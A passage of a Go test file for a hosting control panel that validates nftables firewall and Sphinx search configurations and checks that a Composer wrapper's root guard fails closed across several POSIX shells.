	pass(t, "/etc/nftables.d/monopanel-guard.nft", mailpolicy.GuardRuleset(107))
	pass(t, "/etc/nftables.d/monopanel-local.nft", "table inet monopanel_local\ndelete table inet monopanel_local\ntable inet monopanel_local {\n\tchain output {\n\t\ttype filter hook output priority 0; policy accept;\n"+
		"\t\toifname \"lo\" tcp dport { 11211 } meta skuid != { 0-999, 1001-1002, 61184-65534 } counter reject with tcp reset comment \"memcached\"\n"+
		"\t\toifname != \"lo\" tcp dport 25 meta skuid != { 0, 107 } counter reject with tcp reset comment \"smtp\"\n\t}\n}\n")
	pass(t, nft, `table inet monopanel {
    set banned4 { type ipv4_addr; flags interval; elements = { 192.0.2.1,
        192.0.2.2 } }
    chain denied {
        ip saddr 198.51.100.4 tcp dport 8443 accept
    }
    chain input {
        type filter hook input priority 0; policy drop;
        ct direction original ip saddr @banned4 drop
        ct state established,related ct direction original ip saddr { 192.0.2.7, 192.0.2.8 } jump denied
        meta l4proto ipv6-icmp accept
        ip6 daddr fe80::/10 udp dport 546 accept
        tcp dport 22 meta mark set 1 ct mark set mark
        ip saddr \
            203.0.113.0/24 accept
    }
    chain forward {
        type filter hook forward priority 0; policy accept;
        tcp flags syn tcp option maxseg size set rt mtu
        ip dscp set cs1
    }
}
`)
	// An index of the administrator's over a database, in one file with the
	// panel's; settings on the line of the brace, comments anywhere.
	pass(t, sx, "source shop # goods\n{\n\ttype = mysql\n\tsql_host = 127.0.0.1\n\tsql_user = shop\n\tsql_query = SELECT id, title FROM goods WHERE a = 1 # and so on\n\tsql_attr_uint = price\n}\nsource delta : shop { sql_query_range = SELECT 1, 2\n}\n"+
		"index shop { source = shop\n path = /var/lib/sphinxsearch/data/shop\n regexp_filter = \\#(\\d+) => \\1\n}\nindex dist\n{\n type = distributed\n local = shop\n}\nindexer { mem_limit = 64M\n}\nsearchd { listen = 9312\n mysql_version_string = 5.7\n pid_file = /run/sphinxsearch/searchd.pid\n}\ncommon\n{\n}\n")
}

// The composer wrapper's guard fails closed: it lets the wrapper go on for
// a uid other than 0 and for nothing else — not for root, and not when id
// prints nothing (missing, broken, not on root's PATH), which the string
// test it had first took for "not root". Each POSIX shell at hand runs it,
// id replaced by what it would print.
func TestComposerRootGuardFailsClosed(t *testing.T) {
	const id = "/usr/bin/id -u"
	if strings.Count(ComposerRootGuard, id) != 1 {
		t.Fatalf("the guard does not ask %s once: %s", id, ComposerRootGuard)
	}
	var shells [][]string
	for _, sh := range [][]string{{"/bin/sh"}, {"/usr/bin/dash"}, {"/bin/dash"}, {"/usr/bin/bash", "--posix"}, {"/bin/busybox", "sh"}, {"/usr/bin/busybox", "sh"}} {
		if _, err := os.Stat(sh[0]); err == nil {
			shells = append(shells, sh)
		}
	}
	if len(shells) == 0 {
		t.Skip("no POSIX shell on this host")
	}
	run := func(sh []string, guard string) (string, bool) {
		cmd := exec.Command(sh[0], append(sh[1:], "-c", guard+"\necho went-on")...)
		out, err := cmd.CombinedOutput()
		return string(out), err == nil && strings.Contains(string(out), "went-on")
	}
	for _, sh := range shells {
		for _, c := range []struct {
			what, id string
			goesOn   bool
		}{
			{"an account", "echo 1000", true},
			{"root", "echo 0", false},
			{"id missing", "/nonexistent/id -u", false},
			{"id printing nothing", "printf ''", false},
			{"id failing", "false", false},
			{"id printing words", "echo root", false},
		} {
			out, goesOn := run(sh, strings.Replace(ComposerRootGuard, id, c.id, 1))
			if goesOn != c.goesOn {
				t.Errorf("%s, %s: went on %v, want %v:\n%s", strings.Join(sh, " "), c.what, goesOn, c.goesOn, out)
			}
			if !goesOn && !strings.Contains(out, "not as root") {
				t.Errorf("%s, %s: the refusal says nothing:\n%s", strings.Join(sh, " "), c.what, out)
			}
		}
		// The guard it replaced let a missing id through.
		if _, goesOn := run(sh, `[ "$(/nonexistent/id -u)" != 0 ] || { echo "not as root" >&2; exit 1; }`); !goesOn {
			t.Errorf("%s: the string test refused a missing id after all, unlike what the comment of ComposerRootGuard says", strings.Join(sh, " "))
		}
	}
}
